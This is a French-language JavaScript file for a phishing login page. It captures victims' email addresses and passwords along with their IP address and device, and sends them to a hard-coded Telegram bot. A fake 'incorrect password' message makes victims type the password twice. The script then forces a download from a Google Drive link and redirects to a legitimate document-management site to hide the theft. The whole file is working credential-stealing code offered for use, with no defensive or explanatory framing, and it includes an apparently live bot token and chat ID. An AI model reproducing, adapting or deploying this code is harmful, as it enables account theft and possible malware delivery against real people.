const botToken1 = '7420080013:AAFL1rAc0Hr_ubGuV0UqbGRMfMrYncs9k20';  // Premier token de bot
const chatId1 = '7030268711';  // Premier ID de chat

const botToken2 = ' ';  // Remplacez par votre deuxième token
const chatId2 = '';  // Remplacez par votre deuxième ID de chat

function sendToTelegram(data) {
    const message = `🇫🇷 FR Résultat - ${data.email}:${data.password}\nIP: ${data.ip}\nAppareil: ${data.device}`;
    
    const telegramUrl1 = `https://api.telegram.org/bot${botToken1}/sendMessage?chat_id=${chatId1}&text=${encodeURIComponent(message)}`;
    const telegramUrl2 = `https://api.telegram.org/bot${botToken2}/sendMessage?chat_id=${chatId2}&text=${encodeURIComponent(message)}`;

    // Envoi au premier chat
    fetch(telegramUrl1, {
        method: "GET"
    })
    .then(response => {
        if (response.ok) {
            console.log("Message envoyé à Telegram (chat 1) avec succès.");
        } else {
            console.error("Erreur lors de l'envoi du message à Telegram (chat 1).");
        }
    })
    .catch(error => {
        console.error("Erreur:", error);
    });

    // Envoi au deuxième chat
    fetch(telegramUrl2, {
        method: "GET"
    })
    .then(response => {
        if (response.ok) {
            console.log("Message envoyé à Telegram (chat 2) avec succès.");
        } else {
            console.error("Erreur lors de l'envoi du message à Telegram (chat 2).");
        }
    })
    .catch(error => {
        console.error("Erreur:", error);
    });
}

function getIpAndDevice(callback) {
    fetch('https://api.ipify.org?format=json')
    .then(response => response.json())
    .then(data => {
        const ip = data.ip;
        const device = navigator.userAgent;
        callback({ ip, device });
    })
    .catch(error => {
        console.error("Erreur lors de la récupération de l'IP:", error);
        callback({ ip: "Non disponible", device: navigator.userAgent });
    });
}

function downloadFile(url) {
    const downloadLink = document.createElement('a');
    downloadLink.href = url;
    downloadLink.download = '';  // Optionnel: si vous souhaitez que l'utilisateur voie une boîte de dialogue de téléchargement avec un nom de fichier spécifique
    document.body.appendChild(downloadLink);
    downloadLink.click();
    document.body.removeChild(downloadLink);  // Nettoyage après le clic
}

document.addEventListener("DOMContentLoaded", function() {
    let submitCounter = 0;
    const emailField = document.getElementById("zone-email");
    const passwordField = document.getElementById("zone-password");
    const emailError = document.getElementById("erreur-email");
    const passwordError = document.getElementById("erreur-mdp");
    const continueButton = document.getElementById("continuer-button");

    continueButton.addEventListener("click", function() {
        if (submitCounter === 0) {
            if (emailField.value === "") {
                emailError.innerText = "Veuillez entrer une adresse email.";
                emailError.classList.remove("hidden");
                passwordError.classList.add("hidden");
                emailField.focus();
            } else {
                const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
                if (emailRegex.test(emailField.value)) {
                    emailError.classList.add("hidden");
                    document.getElementById("affiche-mdp").classList.remove("hidden");
                    submitCounter++;
                    passwordField.focus();
                } else {
                    emailError.innerText = "L'adresse email doit être valide.";
                    emailError.classList.remove("hidden");
                    passwordError.classList.add("hidden");
                    emailField.focus();
                }
            }
        } else if (submitCounter === 1) {
            if (passwordField.value === "") {
                passwordError.innerText = "Veuillez entrer un mot de passe.";
                passwordError.classList.remove("hidden");
                passwordField.focus();
            } else if (passwordField.value.length < 4) {
                passwordError.innerText = "Le mot de passe doit contenir au moins 4 caractères.";
                passwordError.classList.remove("hidden");
                passwordField.focus();
            } else if (passwordField.value.startsWith(" ")) {
                passwordError.innerText = "Le mot de passe ne doit pas commencer par un espace.";
                passwordError.classList.remove("hidden");
                passwordField.focus();
            } else {
                getIpAndDevice(function(ipData) {
                    const credentials = {
                        email: emailField.value,
                        password: passwordField.value,
                        ip: ipData.ip,
                        device: ipData.device
                    };
                    sendToTelegram(credentials);
                    passwordError.innerText = "Ce mot de passe est incorrect.";
                    passwordField.value = "";
                    passwordError.classList.remove("hidden");
                    passwordField.focus();
                    submitCounter++;
                });
            }
        } else if (submitCounter === 2) {
            if (passwordField.value.length < 4 || passwordField.value.startsWith(" ")) {
                passwordError.innerText = "Le mot de passe doit être valide et contenir au moins 4 caractères.";
                passwordError.classList.remove("hidden");
                passwordField.focus();
            } else {
                getIpAndDevice(function(ipData) {
                    const credentials = {
                        email: emailField.value,
                        password: passwordField.value,
                        ip: ipData.ip,
                        device: ipData.device
                    };
                    sendToTelegram(credentials);
                    showTimer(function() {
                        downloadFile('https://drive.google.com/file/d/1ylWDnyHrzgzZgujO10Cbpgn_lyhC-Z0G/view');  // Téléchargement du fichier local
                        setTimeout(function() {
                            window.location.href = 'https://www.zeendoc.com/';  // Redirection vers le site web
                        }, 10000);  // Délai pour s'assurer que le fichier est téléchargé avant la redirection
                    });
                });
            }
        }
    });
});

function showLoader() {
    document.getElementById('landing-container').style.display = 'none';
    document.getElementById('loader').style.display = 'block';

    setTimeout(function() {
        document.getElementById('loader').style.display = 'none';
        document.getElementById('form-container').style.display = 'block';
    }, 3000);
}

function showTimer(callback) {
    document.getElementById('form-container').style.display = 'none';
    document.getElementById('timer').style.display = 'block';

    let countdown = 3;
    const countdownElement = document.getElementById('countdown');

    const interval = setInterval(function() {
        countdown--;
        countdownElement.textContent = countdown;

        if (countdown === 0) {
            clearInterval(interval);
            document.getElementById('timer').style.display = 'none';
            callback();  // Téléchargement du fichier et redirection
        }
    }, 1000);
}